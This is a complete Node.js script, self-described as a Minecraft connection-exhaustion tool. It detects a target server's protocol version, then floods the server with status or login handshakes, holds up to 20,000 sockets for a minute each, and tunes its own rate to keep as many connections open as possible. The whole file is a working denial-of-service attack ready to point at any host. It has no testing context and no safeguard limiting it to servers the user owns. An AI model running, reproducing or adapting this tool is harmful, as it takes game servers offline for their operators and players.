#!/usr/bin/env node
// mcf.js <host> <port> [maxRate]
// General Minecraft connection-exhaustion tool.
// Auto-detects protocol version, then self-tunes rate to maximise held
// connections while keeping the error rate low.
//
// env:
//   MODE=status|login|mix   connection type (default status)
//   MAX_INFLIGHT=<n>        socket ceiling (default 20000)
//   PAD=1                   pad hostname (only if not behind a proxy)
const net = require('net');
const crypto = require('crypto');

const HOST = process.argv[2];
const PORT = parseInt(process.argv[3], 10);
const MAX_RATE = parseInt(process.argv[4] || '1200', 10);
const MODE = process.env.MODE || 'status';
const MAX_INFLIGHT = parseInt(process.env.MAX_INFLIGHT || '20000', 10);
const PAD = process.env.PAD === '1';
const HOLD_MS = 60000;

if (!HOST || !PORT) {
  console.error('usage: node mcf.js <host> <port> [maxRate]');
  process.exit(1);
}

const vi = n => {
  const o = []; n >>>= 0;
  do { let b = n & 0x7f; n >>>= 7; if (n) b |= 0x80; o.push(b); } while (n);
  return Buffer.from(o);
};
const fr = p => Buffer.concat([vi(p.length), p]);
const addrBuf = Buffer.from(PAD ? HOST + '.' + 'x'.repeat(180) : HOST);
const portBuf = Buffer.alloc(2);
portBuf.writeUInt16BE(PORT);

const handshake = (proto, state) => fr(Buffer.concat([
  vi(0), vi(proto), vi(addrBuf.length), addrBuf, portBuf, vi(state)
]));
const statusReq = fr(Buffer.from([0]));

function loginStart(proto) {
  const n = Buffer.from('b' + crypto.randomBytes(8).toString('hex').slice(0, 15));
  const parts = [vi(0), vi(n.length), n];
  if (proto >= 764) parts.push(crypto.randomBytes(16));
  return fr(Buffer.concat(parts));
}

// --- probe the version ---
function detect() {
  return new Promise(resolve => {
    const s = net.connect(PORT, HOST, () =>
      s.write(Buffer.concat([handshake(774, 1), statusReq])));
    const chunks = [];
    let done = false;
    const fin = v => { if (done) return; done = true; s.destroy(); resolve(v); };
    s.on('data', c => {
      chunks.push(c);
      const b = Buffer.concat(chunks);
      const i = b.indexOf(0x7b);
      if (i < 0) return;
      const j = b.lastIndexOf(0x7d);
      if (j <= i) return;
      try {
        const o = JSON.parse(b.slice(i, j + 1).toString('utf8'));
        if (o && o.version && o.version.protocol) fin(o.version.protocol);
      } catch (e) {}
    });
    s.on('error', () => fin(null));
    s.setTimeout(5000, () => fin(null));
  });
}

let proto = 774, rate = 40, held = 0, inflight = 0;
let okWin = 0, errWin = 0, peak = 0;

function open() {
  if (inflight >= MAX_INFLIGHT) return;
  inflight++;
  const useLogin = MODE === 'login' || (MODE === 'mix' && Math.random() < 0.2);
  const payload = useLogin
    ? Buffer.concat([handshake(proto, 2), loginStart(proto)])
    : Buffer.concat([handshake(proto, 1), statusReq]);

  const s = net.connect(PORT, HOST);
  let done = false, counted = false;
  const fin = () => {
    if (done) return;
    done = true;
    if (counted) held--;
    inflight--;
    s.destroy();
  };
  s.setNoDelay(true);
  s.on('connect', () => { counted = true; held++; okWin++; if (held > peak) peak = held; s.write(payload); });
  s.on('data', () => {});
  s.on('end', fin);
  s.on('error', () => { errWin++; fin(); });
  s.setTimeout(HOLD_MS, fin);
}

(async () => {
  const d = await detect();
  if (d) proto = d;
  console.log(`target ${HOST}:${PORT} proto=${proto} mode=${MODE} maxRate=${MAX_RATE} maxInflight=${MAX_INFLIGHT}`);

  setInterval(() => {
    const n = Math.max(1, Math.round(rate / 20));
    for (let i = 0; i < n; i++) open();
  }, 50);

  setInterval(() => {
    const total = okWin + errWin;
    const errPct = total ? errWin / total : 0;
    if (errPct > 0.25) rate = Math.max(20, Math.round(rate * 0.7));
    else if (errPct < 0.05) rate = Math.min(MAX_RATE, Math.round(rate * 1.3));
    console.log(`held=${held} peak=${peak} inflight=${inflight} rate=${rate} ok/s=${Math.round(okWin / 3)} err/s=${Math.round(errWin / 3)} err%=${(errPct * 100).toFixed(0)}`);
    okWin = 0; errWin = 0;
  }, 3000);

  process.on('SIGINT', () => { console.log(`\npeak held ${peak}`); process.exit(0); });
})();